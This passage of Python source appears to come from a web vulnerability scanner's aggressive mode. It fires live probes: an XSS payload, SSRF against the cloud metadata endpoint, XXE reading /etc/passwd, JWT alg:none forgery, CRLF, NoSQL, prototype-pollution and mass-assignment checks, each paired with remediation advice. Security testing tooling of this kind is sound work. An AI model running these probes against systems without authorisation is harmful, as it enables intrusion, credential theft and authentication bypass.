                            remediation="Use parameterised queries / prepared statements and an allow-list of expected values.",
                            url=turl, method=tgt["method"], body=tbody, headers=({"Content-Type": tct} if tct else {}),
                            replay={"kind": "boolean_diff", "target": tgt, "loc": loc, "name": name, "base_val": base_val,
                                    "true_s": true_s, "false_s": false_s, "status": rt.status, "size": rt.size,
                                    "body_sha256": rt.body_sha256},
                            candidate=turl))
                        break
        return out

    async def _check_xss(self, af, targets, budget):
        out, used = [], 0
        for tgt in targets:
            for loc, name in self._prio(tgt, set()):
                if used >= budget or af.exhausted or self.should_stop():
                    return out
                marker = "pxss" + _rand(6)
                payload = f'"><svg/onload=_{marker}()>'
                needle = f"<svg/onload=_{marker}()>"
                r, url, body, ct = await self._send(af, tgt, loc, name, payload)
                used += 1
                if r is None:
                    continue
                if needle in r.text and r.headers.get("content-type", "").lower().startswith(("text/html", "application/xhtml")):
                    idx = r.text.find(needle)
                    ex = re.sub(r"\s+", " ", r.text[max(0, idx - 30): idx + len(needle) + 20])
                    out.append(self._finding(
                        check_id="aggr.xss", title=f"Reflected XSS via '{name}'", cwe=_CWE["aggr.xss"],
                        description=("An injected HTML/JS payload was reflected unescaped into the HTML response, confirming "
                                     "reflected cross-site scripting."),
                        evidence=f"{loc} param={name!r} payload={payload!r} reflected unescaped; excerpt: {ex}",
                        remediation="Context-aware output encoding for all user input rendered into HTML, plus a strict CSP.",
                        url=url, method=tgt["method"], body=body, headers=({"Content-Type": ct} if ct else {}),
                        replay={"kind": "contains", "needle": needle, "html_only": True, "follow_redirects": True,
                                "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                        candidate=url))
        return out

    async def _check_open_redirect(self, af, targets, budget):
        out, used = [], 0
        for tgt in targets:
            for loc, name in [(l, n) for (l, n) in self._injectables(tgt) if n.lower() in REDIRECT_PARAMS]:
                for val in (f"https://{REDIRECT_CANARY}/", f"//{REDIRECT_CANARY}/"):
                    if used >= budget or af.exhausted or self.should_stop():
                        return out
                    r, url, body, ct = await self._send(af, tgt, loc, name, val, follow_redirects=False)
                    used += 1
                    if r is None:
                        continue
                    loc_h = r.headers.get("location", "")
                    if r.status in (301, 302, 303, 307, 308) and REDIRECT_CANARY in (urlparse(loc_h).hostname or ""):
                        out.append(self._finding(
                            check_id="aggr.open_redirect", title=f"Open redirect via '{name}'", cwe=_CWE["aggr.open_redirect"],
                            description=("The server issued an HTTP redirect to an attacker-controlled external host supplied in "
                                         "the parameter, confirming an open redirect (phishing / OAuth token-theft primitive)."),
                            evidence=f"{loc} param={name!r} value={val!r} -> HTTP {r.status} Location: {loc_h}",
                            remediation=("Redirect only to an allow-list of internal paths/hosts; reject absolute and "
                                         "protocol-relative URLs."),
                            url=url, method=tgt["method"], body=body, headers=({"Content-Type": ct} if ct else {}),
                            replay={"kind": "redirect", "canary": REDIRECT_CANARY, "follow_redirects": False,
                                    "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                            candidate=url))
                        break
        return out

    async def _check_ssrf(self, af, targets, budget):
        out, used = [], 0
        for tgt in targets:
            for loc, name in [(l, n) for (l, n) in self._injectables(tgt) if n.lower() in SSRF_PARAMS]:
                if used >= budget or af.exhausted or self.should_stop():
                    return out
                r, url, body, ct = await self._send(af, tgt, loc, name, SSRF_METADATA_URL)
                used += 1
                if r is None:
                    continue
                m = re.search(SSRF_METADATA_RX, r.text[:200_000], re.I)
                if m and ("meta-data" in r.text.lower() or "security-credentials" in r.text.lower()
                          or re.search(r"\bami-id\b|instance-id", r.text, re.I)):
                    out.append(self._finding(
                        check_id="aggr.ssrf", title=f"Server-Side Request Forgery via '{name}'", cwe=_CWE["aggr.ssrf"],
                        description=("The server fetched the cloud instance-metadata endpoint (169.254.169.254) on our behalf and "
                                     "returned its content, confirming SSRF with access to internal metadata."),
                        evidence=f"{loc} param={name!r} value={SSRF_METADATA_URL!r} -> metadata returned ({m.group(0)!r})",
                        remediation=("Validate/allow-list outbound URLs, block link-local/private ranges, require IMDSv2."),
                        url=url, method=tgt["method"], body=body, headers=({"Content-Type": ct} if ct else {}),
                        replay={"kind": "regex", "pattern": SSRF_METADATA_RX, "follow_redirects": True,
                                "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                        candidate=url))
        return out

    async def _check_graphql(self, af, root, extra_paths, budget):
        out, used = [], 0
        paths = list(dict.fromkeys(GRAPHQL_PATHS + list(extra_paths or [])))
        body = json.dumps(GRAPHQL_INTROSPECT)
        for path in paths:
            if used >= budget or af.exhausted or self.should_stop():
                return out
            url = urljoin(root, path)
            r = await af.request("POST", url, body=body, content_type="application/json")
            used += 1
            if r is None:
                continue
            if "__schema" in r.text:
                try:
                    data = json.loads(r.text)
                    ok = bool(((data.get("data") or {}).get("__schema") or {}))
                except Exception:
                    ok = "__schema" in r.text
                if ok:
                    out.append(self._finding(
                        check_id="aggr.graphql", title="GraphQL introspection enabled", cwe=_CWE["aggr.graphql"],
                        description=("The GraphQL endpoint answered a full introspection query, exposing the entire schema "
                                     "(types, queries, mutations)."),
                        evidence=f"endpoint={url} -> introspection __schema returned ({len(r.text)} bytes)",
                        remediation="Disable introspection in production; enforce query depth/complexity limits and auth.",
                        url=url, method="POST", body=body, headers={"Content-Type": "application/json"},
                        replay={"kind": "introspection", "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                        candidate=url))
                    break
        return out

    async def _check_xxe(self, af, root, budget):
        out, used = [], 0
        for path in XXE_PATHS:
            if used >= budget or af.exhausted or self.should_stop():
                return out
            url = urljoin(root, path) if path else root
            r = await af.request("POST", url, body=XXE_PAYLOAD, content_type="application/xml")
            used += 1
            if r is None:
                continue
            m = re.search(LFI_PASSWD_RX, r.text[:200_000], re.I)
            if m:
                ex = re.sub(r"\s+", " ", r.text[max(0, m.start() - 10): m.end() + 80])
                out.append(self._finding(
                    check_id="aggr.xxe", title="XML External Entity (XXE) file disclosure", cwe=_CWE["aggr.xxe"],
                    description=("The XML parser resolved an external entity pointing at /etc/passwd and returned its contents, "
                                 "confirming XXE (arbitrary file read; often pivots to SSRF)."),
                    evidence=f"endpoint={url} -> entity expanded to {m.group(0)!r}; excerpt: {ex}",
                    remediation=("Disable external entities and DTDs in the XML parser (FEATURE_SECURE_PROCESSING / "
                                 "disallow-doctype-decl)."),
                    url=url, method="POST", body=XXE_PAYLOAD, headers={"Content-Type": "application/xml"},
                    replay={"kind": "regex", "pattern": LFI_PASSWD_RX, "follow_redirects": True,
                            "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                    candidate=url))
                break
        return out

    async def _check_jwt(self, af, final_url, recon, budget):
        out, used = [], 0
        cookies = {}
        for sc in (recon.get("set_cookies_raw") or []):
            if "=" in sc:
                nm, _, rest = sc.partition("=")
                val = rest.split(";", 1)[0].strip()
                if _is_jwt(val):
                    cookies[nm.strip()] = val
        for name, tok in list(cookies.items())[:2]:
            if used >= budget or af.exhausted or self.should_stop():
                return out
            try:
                parts = tok.split(".")
                none_hdr = _b64url(json.dumps({"alg": "none", "typ": "JWT"}).encode())
                forged = f"{none_hdr}.{parts[1]}."
                bogus = parts[0] + "." + parts[1] + "." + (parts[2][:-2] + "zz" if len(parts[2]) > 2 else "zz")
            except Exception:
                continue
            r_none = await af.request("GET", final_url, headers={"Cookie": f"{name}={forged}"})
            r_bogus = await af.request("GET", final_url, headers={"Cookie": f"{name}={bogus}"})
            used += 2
            if r_none is None or r_bogus is None:
                continue
            if r_none.status == 200 and (r_bogus.status in (401, 403)
                                         or abs(len(r_none.text) - len(r_bogus.text)) > max(80, int(0.1 * (len(r_bogus.text) or 1)))):
                out.append(self._finding(
                    check_id="aggr.jwt_none", title=f"JWT 'alg:none' signature bypass (cookie '{name}')", cwe=_CWE["aggr.jwt_none"],
                    description=("The application accepted a JWT re-signed with \"alg\":\"none\" (no signature) while rejecting a "
                                 "token with a tampered signature, confirming a JWT signature-bypass flaw (auth bypass / spoofing)."),
                    evidence=(f"cookie={name!r} alg:none -> HTTP {r_none.status} ({len(r_none.text)}B); "
                              f"tampered-sig -> HTTP {r_bogus.status} ({len(r_bogus.text)}B)"),
                    remediation=("Pin the accepted algorithm server-side, reject 'none', verify the signature, validate exp/aud/iss."),
                    url=final_url, method="GET", body=None, headers={"Cookie": f"{name}={forged}"},
                    replay={"kind": "jwt_none", "cookie_name": name, "forged": forged, "accept_status": 200,
                            "status": r_none.status, "size": r_none.size, "body_sha256": r_none.body_sha256},
                    candidate=final_url))
        return out

    # --------------------------------------------------------------- enhancement checks
    def _base_url(self, tgt):
        _, u, _, _ = self._materialize(tgt, "__none__", "__none__", "")
        return u

    def _distinct_urls(self, targets, root, limit=25):
        urls, seen = [], set()
        for u in [root] + [self._base_url(t) for t in targets]:
            key = urlparse(u).path or "/"
            if key in seen:
                continue
            seen.add(key)
            urls.append(u)
            if len(urls) >= limit:
                break
        return urls

    async def _check_cors(self, af, targets, root, budget):
        out, used = [], 0
        for url in self._distinct_urls(targets, root, 25):
            if used >= budget or af.exhausted or self.should_stop():
                return out
            r = await af.request("GET", url, headers={"Origin": CORS_CANARY_ORIGIN})
            used += 1
            if r is None:
                continue
            acao = (r.headers.get("access-control-allow-origin", "") or "").strip()
            acac = (r.headers.get("access-control-allow-credentials", "") or "").strip().lower()
            if acao == CORS_CANARY_ORIGIN:
                cred = acac == "true"
                out.append(self._finding(
                    check_id="aggr.cors",
                    title="CORS misconfiguration — arbitrary Origin reflected" + (" with credentials" if cred else ""),
                    cwe=_CWE["aggr.cors"],
                    description=("The server reflected an arbitrary attacker-supplied Origin in Access-Control-Allow-Origin"
                                 + (" together with Access-Control-Allow-Credentials: true, letting a malicious site read "
                                    "authenticated cross-origin responses." if cred else
                                    ", permitting cross-origin reads of the response.")),
                    evidence=(f"Origin: {CORS_CANARY_ORIGIN} -> Access-Control-Allow-Origin: {acao}; "
                              f"Access-Control-Allow-Credentials: {acac or 'absent'}"),
                    remediation=("Reflect Origin only from a strict server-side allow-list; never pair a reflected or wildcard "
                                 "origin with Access-Control-Allow-Credentials: true."),
                    url=url, method="GET", headers={"Origin": CORS_CANARY_ORIGIN},
                    replay={"kind": "resp_header", "header": "access-control-allow-origin", "needle": CORS_CANARY_ORIGIN,
                            "follow_redirects": True, "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                    candidate=url))
                if cred:
                    break
        return out

    async def _check_host_header(self, af, targets, root, budget):
        out, used = [], 0
        hdr_sets = [{"X-Forwarded-Host": HOSTHDR_CANARY},
                    {"X-Forwarded-Host": HOSTHDR_CANARY, "X-Forwarded-Scheme": "https"},
                    {"Forwarded": f"host={HOSTHDR_CANARY}"}]
        for url in self._distinct_urls(targets, root, 12):
            hit = False
            for hdrs in hdr_sets:
                if used >= budget or af.exhausted or self.should_stop():
                    return out
                r = await af.request("GET", url, headers=hdrs, follow_redirects=False)
                used += 1
                if r is None:
                    continue
                loc = r.headers.get("location", "")
                where = None
                if HOSTHDR_CANARY in (urlparse(loc).hostname or "") or HOSTHDR_CANARY in loc:
                    where = f"Location: {loc}"
                else:
                    m = re.search(r"https?://" + re.escape(HOSTHDR_CANARY), r.text[:200_000])
                    if m:
                        where = f"reflected as absolute URL in body: {m.group(0)}"
                if where:
                    out.append(self._finding(
                        check_id="aggr.host_header", title="Host header injection / cache-poisoning primitive",
                        cwe=_CWE["aggr.host_header"],
                        description=("The application reflected an attacker-controlled Host (supplied via "
                                     + next(iter(hdrs)) + ") into a redirect or an absolute URL in the response, "
                                     "enabling web cache poisoning, password-reset-link poisoning or routing abuse."),
                        evidence=f"{hdrs} -> {where}",
                        remediation=("Build absolute URLs from a fixed configured canonical host; validate Host / "
                                     "X-Forwarded-Host against an allow-list."),
                        url=url, method="GET", headers=hdrs,
                        replay={"kind": "reflect", "needle": HOSTHDR_CANARY, "follow_redirects": False,
                                "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                        candidate=url))
                    hit = True
                    break
            if hit:
                break
        return out

    async def _check_crlf(self, af, targets, budget):
        out, used = [], 0
        marker = "pxcrlf" + _rand(5).lower()
        inj = "\r\n" + CRLF_HEADER + ": " + marker
        for tgt in targets:
            for loc, name in self._prio(tgt, REDIRECT_PARAMS):
                if used >= budget or af.exhausted or self.should_stop():
                    return out
                base = self._fieldval(tgt, loc, name)
                r, url, body, ct = await self._send(af, tgt, loc, name, base + inj, follow_redirects=False)
                used += 1
                if r is None:
                    continue
                got = r.headers.get(CRLF_HEADER.lower(), "") or r.headers.get(CRLF_HEADER, "")
                if marker in got:
                    out.append(self._finding(
                        check_id="aggr.crlf", title=f"CRLF / HTTP response-header injection via '{name}'",
                        cwe=_CWE["aggr.crlf"],
                        description=("A carriage-return/line-feed sequence in the parameter was injected into the HTTP "
                                     "response headers (our marker header was returned verbatim), confirming response "
                                     "splitting (header injection / cache poisoning / reflected-XSS primitive)."),
                        evidence=f"{loc} param={name!r} payload contained CRLF -> response header {CRLF_HEADER}: {marker}",
                        remediation=("Strip CR/LF (and encoded %0d/%0a) from any user input placed in response headers; "
                                     "use a framework API that rejects header-value control characters."),
                        url=url, method=tgt["method"], body=body, headers=({"Content-Type": ct} if ct else {}),
                        replay={"kind": "resp_header", "header": CRLF_HEADER.lower(), "needle": marker,
                                "follow_redirects": False, "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                        candidate=url))
                    return out
        return out

    async def _check_nosqli(self, af, targets, budget):
        out, used = [], 0
        for tgt in targets:
            for loc, name in self._prio(tgt, set()):
                hit = False
                base = self._fieldval(tgt, loc, name)
                for probe in NOSQL_PROBES:
                    if used >= budget or af.exhausted or self.should_stop():
                        return out
                    r, url, body, ct = await self._send(af, tgt, loc, name, base + probe)
                    used += 1
                    if r is None:
                        continue
                    hitpat = None
                    for pat in NOSQL_ERROR_PATTERNS:
                        if re.search(pat, r.text[:200_000], re.I):
                            hitpat = pat
                            break
                    if hitpat:
                        out.append(self._finding(
                            check_id="aggr.nosqli", title=f"NoSQL injection (error-based) via '{name}'",
                            cwe=_CWE["aggr.nosqli"],
                            description=("A NoSQL operator/quote payload produced a database driver error (e.g. MongoDB), "
                                         "confirming the value reaches a NoSQL query unsanitised."),
                            evidence=f"{loc} param={name!r} payload={base + probe!r} -> NoSQL error matched /{hitpat}/",
                            remediation=("Validate and type-cast inputs; reject object/operator inputs where a scalar is "
                                         "expected; use parameterised query builders and never surface driver errors."),
                            url=url, method=tgt["method"], body=body, headers=({"Content-Type": ct} if ct else {}),
                            replay={"kind": "regex", "pattern": "|".join(NOSQL_ERROR_PATTERNS), "follow_redirects": True,
                                    "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                            candidate=url))
                        hit = True
                        break
                if hit:
                    break
        return out

    async def _check_proto_pollution(self, af, targets, budget):
        out, used = [], 0
        marker = "pxpp" + _rand(6).lower()
        for tgt in targets:
            if tgt.get("body_kind") != "json" or tgt["method"] != "POST":
                continue
            if used >= budget or af.exhausted or self.should_stop():
                return out
            method, url, _, _ = self._materialize(tgt, "__none__", "__none__", "")
            fields = dict(tgt.get("body") or {})
            fields["__proto__"] = {marker: marker}
            payload = json.dumps(fields)
            r = await af.request("POST", url, body=payload, content_type="application/json")
            used += 1
            if r is None:
                continue
            # Confirm the polluted marker leaked back as an OWN property (merge into prototype),
            # while the literal "__proto__" wrapper is NOT echoed (which would just be input echo).
            if marker in r.text and "__proto__" not in r.text:
                out.append(self._finding(
                    check_id="aggr.proto_pollution", title="Prototype pollution (server-side)",
                    cwe=_CWE["aggr.proto_pollution"],
                    description=("A JSON body with a __proto__ override caused our injected property to surface on an object "
                                 "in the response without the __proto__ wrapper, indicating the server merged attacker input "
                                 "into Object.prototype (prototype pollution → DoS / property smuggling / potential RCE)."),
                    evidence=f"endpoint={url} body contained __proto__.{marker} -> {marker} reflected as an own property",
                    remediation=("Reject __proto__/constructor/prototype keys; use Map or null-prototype objects and a safe "
                                 "recursive-merge that skips dangerous keys."),
                    url=url, method="POST", body=payload, headers={"Content-Type": "application/json"},
                    replay={"kind": "contains", "needle": marker, "follow_redirects": True,
                            "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                    candidate=url))
        return out

    async def _check_mass_assign(self, af, targets, budget):
        out, used = [], 0
        for tgt in targets:
            if tgt.get("body_kind") != "json" or tgt["method"] != "POST":
                continue
            if used >= budget or af.exhausted or self.should_stop():
                return out
            orig = dict(tgt.get("body") or {})
            extra = {k: v for k, v in MASS_ASSIGN_FIELDS.items() if k not in orig}
            if not extra:
                continue
            method, url, _, _ = self._materialize(tgt, "__none__", "__none__", "")
            payload = json.dumps({**orig, **extra})
            r = await af.request("POST", url, body=payload, content_type="application/json")
            used += 1
            if r is None:
                continue
            # Confirm an injected privileged field is echoed back with our exact value.
            echoed = None
            for k, v in extra.items():
                if re.search(r'"' + re.escape(k) + r'"\s*:\s*"?' + re.escape(str(v)).lower() + r'"?', r.text.lower()):
                    echoed = (k, v)
                    break
            if echoed:
                out.append(self._finding(
                    check_id="aggr.mass_assign", title=f"Mass assignment — privileged field '{echoed[0]}' bound",
                    cwe=_CWE["aggr.mass_assign"],
                    description=("The endpoint accepted and reflected an unexpected privileged field we injected into the "
                                 "request body, confirming mass assignment / auto-binding of unintended attributes "
                                 "(privilege escalation / data tampering)."),
                    evidence=f"endpoint={url} injected {echoed[0]}={echoed[1]!r} -> reflected in the response object",
                    remediation=("Bind only an explicit allow-list of writable fields (DTO / strong-params); never auto-bind "
                                 "the whole request body to a model."),
                    url=url, method="POST", body=payload, headers={"Content-Type": "application/json"},
                    replay={"kind": "contains", "needle": f'"{echoed[0]}"', "follow_redirects": True,
                            "status": r.status, "size": r.size, "body_sha256": r.body_sha256},
                    candidate=url))
        return out

    # --------------------------------------------------------------- main
    async def run(self, final_url, recon, guard, *, max_requests: int = 600, auth: Optional[object] = None):
        self.log("Aggressive mode: active exploitation checks starting (gated, non-destructive, GET/POST only).", "info")
        self.ran = True
        findings = []
        cmd_guard = CommandGuard(scan_id=self.scan_id, blocked_methods={"DELETE", "PUT", "PATCH", "TRACE", "CONNECT"},
                                 allowed_methods={"GET", "HEAD", "OPTIONS", "POST"})
        cmd_guard.max_impact = "probe"
        parsed = urlparse(final_url)
        root = f"{parsed.scheme}://{parsed.netloc}/"
        limits = httpx.Limits(max_connections=8, max_keepalive_connections=4)
        async with httpx.AsyncClient(headers={"User-Agent": USER_AGENT}, limits=limits, verify=TLS_VERIFY) as client:
            af = ActiveFetcher(client, guard, cmd_guard, max_requests=max_requests, log=self.log,
                               scan_id=self.scan_id, should_stop=self.should_stop, label="aggressive", auth=auth)
            html_targets, pages = await self._harvest_html(af, final_url, recon)
            api_targets = await self._harvest_openapi(af, root)
            targets = api_targets + html_targets   # API ops first (richest)
            self.log(f"Aggressive mode: {len(targets)} injection target(s) "
                     f"({len(api_targets)} from OpenAPI, {len(html_targets)} from HTML/{pages} page(s)).", "info")
            targets = targets[:40]
            self.targets = targets   # exposed for the sqlmap agent (no re-crawl)
            graphql_extra = [urlparse(l).path.lstrip("/") for l in (recon.get("links") or []) if "graphql" in l.lower()]
            stages = [
                ("LFI / path traversal", self._check_lfi(af, targets, 120)),
                ("SSTI", self._check_ssti(af, targets, 120)),
                ("Command injection", self._check_cmdi(af, targets, 120)),
                ("SQL injection", self._check_sqli(af, targets, 150)),
                ("Reflected XSS", self._check_xss(af, targets, 80)),
                ("Open redirect", self._check_open_redirect(af, targets, 50)),
                ("SSRF", self._check_ssrf(af, targets, 40)),
                ("GraphQL introspection", self._check_graphql(af, root, graphql_extra, 12)),
                ("XXE", self._check_xxe(af, root, 10)),
                ("JWT alg:none", self._check_jwt(af, final_url, recon, 6)),
                ("CORS misconfiguration", self._check_cors(af, targets, root, 30)),
                ("Host header injection", self._check_host_header(af, targets, root, 24)),
                ("CRLF / header injection", self._check_crlf(af, targets, 80)),
                ("NoSQL injection", self._check_nosqli(af, targets, 120)),
                ("Prototype pollution", self._check_proto_pollution(af, targets, 40)),
                ("Mass assignment", self._check_mass_assign(af, targets, 40)),
            ]
            for label, coro in stages:
                if self.should_stop():
                    break
                try:
                    got = await coro
                except Exception as e:
                    self.log(f"Aggressive check '{label}' error: {e}", "warn")
                    got = []
                if got:
                    self.log(f"Aggressive: {label} -> {len(got)} confirmed finding(s).", "success")
                findings.extend(got)
            self._requests = af.request_count
            self.log(f"Aggressive mode complete: {len(findings)} confirmed finding(s), {af.request_count} active requests.",
                     "success")
        return findings

    # --------------------------------------------------------------- verification replay
    async def replay(self, finding, guard, auth=None):
        from datetime import datetime, timezone
        now = datetime.now(timezone.utc).isoformat()
        probe = finding.get("probe") or {}
        rp = probe.get("replay") or {}
        kind = rp.get("kind")
        orig_hash = (finding.get("original") or {}).get("evidence_sha256")
        cmd_guard = CommandGuard(scan_id=self.scan_id, blocked_methods={"DELETE", "PUT", "PATCH", "TRACE", "CONNECT"},
                                 allowed_methods={"GET", "HEAD", "OPTIONS", "POST"})
        cmd_guard.max_impact = "probe"
        limits = httpx.Limits(max_connections=4, max_keepalive_connections=2)

        def result(matched, status=None, size=None, excerpt=""):
            return {"executed": True, "matched": bool(matched), "status": status, "size": size,
                    "body_sha256": None, "evidence_sha256": orig_hash if matched else None,
                    "excerpt": (excerpt or "")[:300], "replayed_at": now, "shared_request": False,
                    "hash_match": bool(matched and orig_hash),
                    "reason": "aggressive exploitation re-executed against the live target"
                              + ("" if matched else " — the proof did not reproduce")}

        def failed(reason="replay could not be executed"):
            return {"executed": False, "matched": False, "status": None, "size": None, "body_sha256": None,
                    "evidence_sha256": None, "excerpt": "", "replayed_at": now, "shared_request": False,
                    "hash_match": False, "reason": reason}

        async with httpx.AsyncClient(headers={"User-Agent": USER_AGENT}, limits=limits, verify=TLS_VERIFY) as client:
            af = ActiveFetcher(client, guard, cmd_guard, max_requests=12, log=self.log, auth=auth,
                               scan_id=self.scan_id, should_stop=self.should_stop, label="aggr-verify")
            try:
                if kind in ("contains", "regex", "redirect", "introspection"):
                    r = await af.request(probe.get("method", "GET"), probe["url"], body=probe.get("body"),
                                         headers=probe.get("headers") or None,
                                         follow_redirects=rp.get("follow_redirects", True))
                    if r is None:
                        return failed("target did not answer the replay request")
                    if kind == "contains":
                        ok = rp["needle"] in r.text and (not rp.get("html_only")
                              or r.headers.get("content-type", "").lower().startswith(("text/html", "application/xhtml")))
                        return result(ok, r.status, r.size, rp["needle"])
                    if kind == "regex":
                        m = re.search(rp["pattern"], r.text[:400_000], re.I)
                        return result(bool(m), r.status, r.size, m.group(0) if m else "")
                    if kind == "redirect":
                        loc = r.headers.get("location", "")
                        ok = r.status in (301, 302, 303, 307, 308) and rp["canary"] in (urlparse(loc).hostname or "")
                        return result(ok, r.status, r.size, f"Location: {loc}")
                    if kind == "introspection":
                        ok = "__schema" in r.text
                        return result(ok, r.status, r.size, "__schema returned" if ok else "")
                if kind == "resp_header":
                    r = await af.request(probe.get("method", "GET"), probe["url"], body=probe.get("body"),
                                         headers=probe.get("headers") or None,
                                         follow_redirects=rp.get("follow_redirects", True))
                    if r is None:
                        return failed("target did not answer the replay request")
                    val = r.headers.get(rp["header"], "") or ""
                    ok = rp["needle"].lower() in val.lower()
                    return result(ok, r.status, r.size, f"{rp['header']}: {val}")
                if kind == "reflect":
                    r = await af.request(probe.get("method", "GET"), probe["url"], body=probe.get("body"),
                                         headers=probe.get("headers") or None,
                                         follow_redirects=rp.get("follow_redirects", True))
                    if r is None:
                        return failed("target did not answer the replay request")
                    loc = r.headers.get("location", "")
                    ok = (rp["needle"] in loc) or (rp["needle"] in r.text)
                    return result(ok, r.status, r.size, (f"Location: {loc}" if rp["needle"] in loc else "reflected in body"))
                if kind == "contains_math":
                    a, b = random.randint(101, 997), random.randint(101, 997)
                    product = str(a * b)
                    payload = (rp.get("prefix", "") or "") + (rp["wrap"] % (a, b))
                    r, _, _, _ = await self._send(af, rp["target"], rp["loc"], rp["name"], payload)
                    if r is None:
                        return failed("target did not answer the replay request")
                    return result(product in r.text, r.status, r.size, product)
                if kind == "boolean_diff":
                    t, loc, nm, bv = rp["target"], rp["loc"], rp["name"], rp["base_val"]
                    rb, _, _, _ = await self._send(af, t, loc, nm, bv)
                    rt, _, _, _ = await self._send(af, t, loc, nm, bv + rp["true_s"])
                    rf, _, _, _ = await self._send(af, t, loc, nm, bv + rp["false_s"])
                    if not (rb and rt and rf):
                        return failed("target did not answer the replay request")
                    lb, lt, lf = len(rb.text), len(rt.text), len(rf.text)
                    ok = (abs(lt - lb) <= max(30, int(0.03 * lb)) and
                          (abs(lf - lb) > max(80, int(0.12 * lb)) or rf.status != rb.status) and
                          (abs(lt - lf) > max(80, int(0.12 * max(lt, lf, 1))) or rt.status != rf.status))
                    return result(ok, rt.status, rt.size, f"baseline={lb} true={lt} false={lf}")
                if kind == "jwt_none":
                    r = await af.request("GET", probe["url"], headers={"Cookie": f"{rp['cookie_name']}={rp['forged']}"})
                    if r is None:
                        return failed("target did not answer the replay request")
                    return result(r.status == rp.get("accept_status", 200), r.status, r.size, f"HTTP {r.status}")
            except Exception as e:
                return failed(f"replay error: {e}")
        return failed("unknown replay kind")
